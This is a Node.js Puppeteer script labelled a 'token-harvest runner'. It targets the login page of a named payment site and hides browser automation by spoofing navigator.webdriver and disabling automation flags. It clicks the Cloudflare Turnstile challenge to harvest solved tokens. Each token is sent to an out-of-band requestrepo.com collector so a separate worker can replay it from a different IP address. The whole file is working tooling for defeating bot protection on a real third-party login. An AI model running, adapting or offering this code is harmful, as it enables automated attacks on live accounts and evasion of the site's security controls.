// R42c: token-harvest runner. Solves fresh Turnstile tokens on systemcontrol login (Windows headed Chrome) and posts them to OOB /r42tok for the worker to submit from a different egress IP.
const OOB = 'https://sb9ews3i.requestrepo.com';
const fs = require('fs');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const LOG = [];
function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';
const NTOK = 6;
function findBrowsers() {
  return ['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe'].filter(x => fs.existsSync(x));
}
async function getToken(page) {
  try {
    return await page.evaluate(() => {
      const inps = document.querySelectorAll('input[name="cf-turnstile-response"]');
      for (const i of inps) if (i && i.value && i.value.length > 40) return i.value;
      let t = ''; try { t = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {}
      return (t && t.length > 40) ? t : '';
    });
  } catch (e) { return ''; }
}
async function poke(page) {
  try { for (const el of await page.$$('iframe[src*="challenges.cloudflare.com"]')) { const b = await el.boundingBox(); if (b && b.width > 20) { const x = b.x + Math.min(b.width * 0.25, 80), y = b.y + b.height / 2; await page.mouse.move(x - 30, y - 10, { steps: 4 }); await page.mouse.move(x, y, { steps: 8 }); await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350); } } } catch (e) {}
  for (const f of page.frames()) { if (!/challenges\.cloudflare\.com/.test(f.url())) continue; try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {} }
}
async function waitTokenDiff(page, prev, budgetMs, tag) {
  const t0 = Date.now(); let i = 0;
  while (Date.now() - t0 < budgetMs) {
    await sleep(1500); i++;
    const t = await getToken(page);
    if (t && t !== prev && t.length > 40) { L('TOKEN ' + tag + ' len=' + t.length + ' t=' + new Date().toISOString().slice(11, 19)); return t; }
    if (i % 3 === 1) await poke(page);
  }
  L('NO_TOKEN ' + tag); return '';
}
(async () => {
  const out = { k: 'r42c', ts: new Date().toISOString(), tokens: [] };
  let browser;
  try {
    try { const ipr = await fetch('https://api.ipify.org?format=json', { signal: AbortSignal.timeout(10000) }); out.egress = (await ipr.text()).slice(0, 100); L('EGRESS ' + out.egress); } catch (e) {}
    const puppeteer = require('puppeteer-core');
    const exes = findBrowsers();
    L('ENV platform=' + process.platform + ' browsers=' + JSON.stringify(exes));
    browser = await puppeteer.launch({ executablePath: exes[0], headless: false, defaultViewport: null, protocolTimeout: 180000, args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'] });
    L('LAUNCH ' + (await browser.version()));
    const page = await browser.newPage(); try { await page.setViewport({ width: 1366, height: 900 }); } catch (e) {}
    await page.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
    await page.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    await sleep(1500);
    let tok = await waitTokenDiff(page, '', 90000, 't0');
    L('first token len=' + (tok ? tok.length : 0));
    for (let seq = 0; seq < NTOK; seq++) {
      if (!tok) {
        try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {}
        await sleep(2500); tok = await waitTokenDiff(page, '', 80000, 'rl' + seq);
      }
      if (!tok) { L('SKIP seq=' + seq + ' no token'); continue; }
      const ts = Date.now();
      try {
        const r = await fetch(OOB + '/r42tok?seq=' + seq + '&ts=' + ts + '&d=' + encodeURIComponent(tok), { headers: { 'User-Agent': UAW }, signal: AbortSignal.timeout(15000) });
        L('POSTED seq=' + seq + ' len=' + tok.length + ' http=' + r.status + ' t=' + new Date().toISOString().slice(11, 19));
        out.tokens.push({ seq: seq, len: tok.length, ts: ts });
      } catch (e) { L('POST_ERR seq=' + seq + ' ' + String(e).slice(0, 100)); }
      try { await page.evaluate(() => { try { window.turnstile && window.turnstile.reset && window.turnstile.reset(); } catch (e) {} }); } catch (e) {}
      tok = await waitTokenDiff(page, tok, 45000, 'r' + seq);
      if (!tok) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); tok = await waitTokenDiff(page, '', 80000, 'rlx' + seq); }
    }
    L('sleep 75s for worker');
    await sleep(75000);
  } catch (e) { L('ERR ' + String(e).slice(0, 300)); out.err = String(e).slice(0, 300); }
  try { if (browser) await browser.close(); } catch (e) {}
  out.elapsed_s = Math.round((Date.now() - Date.parse(out.ts)) / 1000);
  out.log = LOG.slice(-80);
  const b64 = Buffer.from(JSON.stringify(out), 'utf8').toString('base64');
  console.log('===R42B64===' + b64);
})();
